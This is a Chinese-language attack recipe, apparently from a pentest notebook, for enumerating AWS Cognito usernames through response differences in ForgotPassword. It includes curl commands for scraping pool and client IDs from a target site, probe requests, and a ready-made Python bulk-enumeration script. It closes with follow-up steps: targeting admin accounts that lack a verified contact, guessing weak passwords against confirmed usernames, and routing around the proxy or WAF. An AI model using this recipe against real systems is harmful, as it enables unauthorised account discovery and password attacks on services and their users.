# AWS Cognito ForgotPassword 用户枚举（无已验证联系方式分支差分）

## 结论/价值

Cognito 的 ForgotPassword **并非对所有情况统一响应**：

| 用户名状态 | 响应 |
|---|---|
| 不存在 | HTTP 200 + `CodeDeliveryDetails`（其中 Destination 是**伪造/掩码**的，不会真发信） |
| 存在，但无已验证 email / phone_number | HTTP 400 `InvalidParameterException`：`Cannot reset password for the user as there is no registered/verified email or phone_number` |
| 存在，且有已验证联系方式 | HTTP 200 + 真实 `CodeDeliveryDetails`（会真的发信） |

因此：

- **400 = 该用户名确定存在**，是干净的正向信号（本条目利用的那一分支）。
- **200 = 不可证否**：可能不存在，也可能存在但已有已验证联系方式。要区分只能靠另外的手段（比对 Destination 掩码、发信副作用、或拿到一个已知存在账号做基线）。

对比之下，`SignUp` / `InitiateAuth` 之类的接口在多数池上已被 AWS 统一化，而 **ForgotPassword 的 "no verified contact" 分支常常是被漏掉的那条**，可以直接当管理员用户名 oracle 用。

## 前置条件

1. 目标的用户池 ID（形如 `eu-west-1_XXXXXXXXX`）与 **App Client ID**。
   - 二者都能从后台/前端登录页拿到：`index.html` 里的 `amazon-cognito-identity-js` 配置、`env.js`、`config.js`、打包后的 JS `UserPoolId`/`ClientId`/`userPoolId` 字面量。
   - App Client ID 是公开标识，不是密钥；拿到即可匿名调用 ForgotPassword。
2. 知道 region（池 ID 的下划线前半段即是）。
3. 出网能直连 `cognito-idp.<region>.amazonaws.com`（多数环境的平台代理也能过；若代理返回统一错误页，加 `--noproxy '*'` 直连）。

## 复现步骤

### 0) 取池信息

```bash
curl -s https://<admin-host>/ | grep -oE '([a-z]{2}-[a-z]+-[0-9]+)_[A-Za-z0-9]{9}'
curl -s https://<admin-host>/env.js
curl -s https://<admin-host>/config.js
# 也看打包 JS：
# curl -s https://<admin-host>/static/js/main.*.js | grep -oE '"?(UserPoolId|ClientId|userPoolId|clientId)"?\s*[:=]\s*"[^"]+"'
```

### 1) 阴性对照（必做，确认 oracle 成立）

```bash
curl -s -w '\nHTTP %{http_code}\n' \
  -X POST 'https://cognito-idp.eu-west-1.amazonaws.com' \
  -H 'Content-Type: application/x-amz-json-1.1' \
  -H 'X-Amz-Target: AWSCognitoIdentityProviderService.ForgotPassword' \
  -d '{"ClientId":"<ClientId>","Username":"zq_rand_a1b2c3"}'
```

期望：

```
HTTP 200
{"CodeDeliveryDetails":{"AttributeName":"email","DeliveryMedium":"EMAIL","Destination":"q***@h***"}}
```

> 注意 `Destination` 的掩码：连随机串都能回一个看起来像真邮箱的掩码，说明它是伪造的。若你的随机基线返回的不是 200，先排查是否 ClientId 错/池错/被 WAF 拦（见「失败原因」）。

### 2) 判定候选用户名

```bash
curl -s -w '\nHTTP %{http_code}\n' \
  -X POST 'https://cognito-idp.eu-west-1.amazonaws.com' \
  -H 'Content-Type: application/x-amz-json-1.1' \
  -H 'X-Amz-Target: AWSCognitoIdentityProviderService.ForgotPassword' \
  -d '{"ClientId":"<ClientId>","Username":"admin"}'
```

命中（存在）：

```
HTTP 400
{"__type":"InvalidParameterException","message":"Cannot reset password for the user as there is no registered/verified email or phone_number"}
```

### 3) 批量枚举

```python
# enum_cognito.py
import json, sys, time, urllib.request

REGION   = "eu-west-1"
CLIENT   = "<ClientId>"
URL      = f"https://cognito-idp.{REGION}.amazonaws.com"

def forgot(username):
    req = urllib.request.Request(
        URL,
        data=json.dumps({"ClientId": CLIENT, "Username": username}).encode(),
        headers={
            "Content-Type": "application/x-amz-json-1.1",
            "X-Amz-Target": "AWSCognitoIdentityProviderService.ForgotPassword",
        },
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=15) as r:
            return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

names = [n.strip() for n in open(sys.argv[1]) if n.strip()]
for n in names:
    code, body = forgot(n)
    verdict = "EXISTS" if (code == 400 and "no registered/verified" in body) else "no-signal"
    print(f"{n:30s} {code} {verdict}")
    time.sleep(1.0)   # 串行限速
```

```bash
python3 enum_cognito.py names.txt
```

## 判据

- `HTTP 400` + `__type=InvalidParameterException` + 含 `no registered/verified email or phone_number` → **确定存在**。
- `HTTP 200` + `CodeDeliveryDetails` → 不存在（或无已验证联系方式之外的情况，见上文「不可证否」）。
- 其它 `__type`（`UserNotFoundException`、`CodeDeliveryFailureException`、`LimitExceededException`）按具体值区分处理。

## 失败时的常见原因

- **全部返回 200，连 admin 也是**：说明该池里 admin 已绑定了已验证邮箱/手机，这条分支失效；改用 Amplify/InitiateAuth 的错误差分，或直接对已确认邮箱走重置流程。
- **全部返回 400 同一句**：确认 `Username` 不是用户池的 **alias 属性**（有些池以 email/phone 作 alias，用用户名查会一直 no user）。改试邮箱形态候选。
- **400 InvalidParameterException 但 message 不同**（如参数校验失败）：说明 ClientId 错、或用错了 App Client（某些 Client 未启用该 auth flow）。
- **`UnrecognizedClientException` / `ResourceNotFoundException`**：池 ID 或 region 拼错。
- **`429 LimitExceededException`**：Cognito 有速率限制，降速到 ≥1.5s/请求；不要并发。
- **经平台代理返回统一 403/502**：加 `--noproxy '*'` 直连 AWS 端点（Cognito 不在目标站 WAF 后面）。

## 后续利用方向

枚举出存在但无已验证联系方式的账号后：

1. 该账号无法自助重置密码 → 若拿到后台其他入口的漏洞（默认口令、JWT 弱密钥、接口越权）可优先打这些**没绑定联系方式的「僵尸管理员」**。
2. 用 `InitiateAuth`（`USER_PASSWORD_AUTH`）对这些确认存在的用户名做定向弱口令尝试，注意 Cognito 有账号级锁定/限流。
3. 存在且有已验证邮箱的账号 → 走真实重置邮件流程（注意可能向真实用户发信，控制频次）。

## 说明

- `ClientId` 是公开的应用标识，不构成凭据泄露；桶 ID 同理。
- 本条目只覆盖**用户枚举**。是否能把枚举出的账号升级为后台登录，取决于该池是否还有其他配置弱点（弱口令、alias、自定义 auth challenge 逻辑），不属于本条范围。
